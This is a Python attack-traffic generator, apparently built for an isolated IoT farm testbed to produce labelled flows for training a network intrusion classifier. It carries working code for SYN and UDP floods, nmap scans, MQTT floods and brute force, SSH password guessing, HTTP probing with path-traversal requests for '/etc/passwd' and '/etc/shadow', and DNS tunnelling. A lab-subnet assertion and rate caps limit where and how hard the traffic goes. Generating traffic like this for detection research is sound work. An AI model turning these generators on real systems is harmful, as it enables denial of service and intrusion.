"""Rate-limited attack generators for the ISOLATED testbed (internal network).

usage: attack.py <type> <target_ip> <duration_s> [rate]
Types: scan | synflood | udpflood | mqtt_flood | mqtt_bruteforce | slow_conn
       quieter families added for the planted-artifact study (benign-looking rates and protocols):
       mqtt_exfil | slow_scan | ssh_bruteforce | http_probe | dns_tunnel

LABELLING MARKER: every attack socket uses a client source port from the
reserved range 20000-29999 (benign traffic uses the kernel range 32768+).
capture/label_flows.py uses this to separate attack flows from the benign flows
of a compromised device, then re-randomises the marker ports so they are NOT a
feature the classifier can exploit.
"""
import base64
import ipaddress
import json
import os
import random
import socket
import struct
import subprocess
import sys
import time

import paho.mqtt.client as mqtt

MARK_LO, MARK_HI = 20000, 29999
atype, target, dur = sys.argv[1], sys.argv[2], float(sys.argv[3])
rate = int(sys.argv[4]) if len(sys.argv) > 4 else 50    # packets (or messages) per second cap
assert ipaddress.ip_address(target) in ipaddress.ip_network("172.30.0.0/24"), \
    "refusing to target anything outside the lab subnet"
end = time.time() + dur
_port = random.randint(MARK_LO, MARK_HI)


def nextport():
    """Cycle through the marker range (>= 10 000 distinct ports before reuse)."""
    global _port
    _port = MARK_LO if _port >= MARK_HI else _port + 1
    return _port


def hping(flags):
    interval = f"u{int(1e6 / max(rate, 1))}"
    # base source port = MARK_LO, incremented per packet by hping3; the caps on rate and
    # duration keep the total under the 10 000-port marker range
    subprocess.run(["timeout", str(int(dur)), "hping3", "-i", interval, "-p", "1883",
                    "-s", str(MARK_LO), "-q", *flags, target],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def mqtt_client(cid, user, pwd):
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=cid)
    c.username_pw_set(user, pwd)
    return c


if atype == "scan":
    # a local SYN scan is very fast; repeat random port windows for the whole session,
    # rate-limited so scan probes do not swamp every other class
    while time.time() < end:
        lo = random.randint(1, 60000)
        subprocess.run(["timeout", str(max(1, int(end - time.time()))), "nmap", "-sS", "-Pn", "-T3",
                        "--max-rate", str(rate), "-g", str(nextport()),
                        "-p", f"{lo}-{lo + 2000}", target],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(random.uniform(0.5, 3))
elif atype == "synflood":
    hping(["-S"])
elif atype == "udpflood":
    hping(["--udp"])
elif atype == "mqtt_flood":                         # authenticated publish flood, many short connections
    n = 0
    while time.time() < end:
        c = mqtt_client(f"flood{n}", "sensor", "T3stbed-Only-Passw0rd!")
        n += 1
        try:
            c.connect(target, 1883, keepalive=10, bind_port=nextport())
            c.loop_start()
            for _ in range(20):
                c.publish("farm/soil/flood", "A" * 512)
                time.sleep(1.0 / rate)
            c.loop_stop(); c.disconnect()
        except Exception:
            time.sleep(0.2)
elif atype == "mqtt_bruteforce":                    # wrong credentials against the broker
    words = ["admin", "123456", "password", "mqtt", "farm", "iot", "root", "toor", "letmein"]
    i = 0
    while time.time() < end:
        c = mqtt_client(f"bf{i}", "admin", words[i % len(words)])
        try:
            c.connect(target, 1883, keepalive=5, bind_port=nextport())
            c.loop_start(); time.sleep(0.05); c.loop_stop(); c.disconnect()
        except Exception:
            pass
        i += 1
        time.sleep(1.0 / max(rate / 10, 1))
elif atype == "slow_conn":                          # many idle TCP connections
    socks = []
    while time.time() < end and len(socks) < 300:
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.settimeout(2)
        try:
            s.bind(("", nextport()))
            s.connect((target, 1883)); socks.append(s)
        except Exception:
            s.close()
        time.sleep(0.05)
    time.sleep(max(0, end - time.time()))
    for s in socks:
        s.close()
elif atype == "mqtt_exfil":                         # valid credentials, sensor-like rate, odd topic and payload
    n = 0
    while time.time() < end:
        c = mqtt_client(f"{random.choice(['soil', 'air', 'pump'])}-{random.randint(0, 9999)}", "sensor", "T3stbed-Only-Passw0rd!")
        try:
            c.connect(target, 1883, keepalive=random.choice([30, 60]), bind_port=nextport())
            c.loop_start()
            for _ in range(random.choice([1, 1, 2])):
                blob = base64.b64encode(os.urandom(random.randint(60, 600))).decode()
                c.publish(f"farm/sync/{random.randint(0, 99)}", json.dumps({"chunk": n, "d": blob}), qos=random.choice([0, 1]))
                n += 1
                time.sleep(random.uniform(0.05, 0.4))
            c.loop_stop(); c.disconnect()
        except Exception:
            pass
        time.sleep(random.expovariate(1 / max(60.0 / max(rate, 1), 0.5)))
elif atype == "slow_scan":                          # full TCP connects, one port every few seconds
    while time.time() < end:
        s = socket.socket(); s.settimeout(1)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("", nextport())); s.connect((target, random.choice([21, 22, 23, 53, 80, 443, 502, 1883, 8080, 8883]
                                                                    + [random.randint(1, 65535)])))
        except Exception:
            pass
        finally:
            s.close()
        time.sleep(random.uniform(1, 6))
elif atype == "ssh_bruteforce":                     # password guesses against a gateway (sshd accepts keys only)
    import paramiko
    guesses = ["admin", "root", "raspberry", "farm2024", "password", "iot", "12345678", "gateway"]
    while time.time() < end:
        s = socket.socket(); s.settimeout(5)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("", nextport())); s.connect((target, 22))
            t = paramiko.Transport(s); t.start_client(timeout=5)
            try:
                t.auth_password(random.choice(["root", "admin", "pi"]), random.choice(guesses))
            except Exception:
                pass
            t.close()
        except Exception:
            s.close()
        time.sleep(random.uniform(2, 8))
elif atype == "http_probe":                         # path probing and login guessing on the web server
    import http.client
    paths = ["/admin", "/login", "/.env", "/wp-login.php", "/config.json", "/api/status.json?node=../../etc/passwd",
             "/cgi-bin/luci", "/server-status", "/ota/../../etc/shadow", "/backup.zip"]
    while time.time() < end:
        try:
            h = http.client.HTTPConnection(target, 80, timeout=3, source_address=("", nextport()))
            if random.random() < 0.3:
                h.request("POST", "/login", body=f"user=admin&pass={random.randint(0, 99999)}",
                          headers={"Content-Type": "application/x-www-form-urlencoded"})
            else:
                h.request("GET", random.choice(paths))
            h.getresponse().read(); h.close()
        except Exception:
            pass
        time.sleep(random.uniform(1, 5))
elif atype == "dns_tunnel":                         # data encoded in query names to the lab resolver
    # a fresh source port per query, as real resolvers use; one socket for all queries made the flow exporter merge
    # them into a handful of flows (smoke run 2: 6 flows)
    while time.time() < end:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1)
        label = base64.b32encode(os.urandom(random.randint(10, 30))).decode().strip("=").lower()
        qname = b"".join(bytes([len(x)]) + x.encode() for x in [label, f"t{random.randint(0, 99)}", "farm", "lab"]) + b"\0"
        q = struct.pack(">HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0) + qname + struct.pack(">HH", 16, 1)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("", nextport())); s.sendto(q, (target, 53)); s.recvfrom(512)
        except Exception:
            pass
        finally:
            s.close()
        time.sleep(random.uniform(0.5, 2.5))
else:
    raise SystemExit(f"unknown attack {atype}")
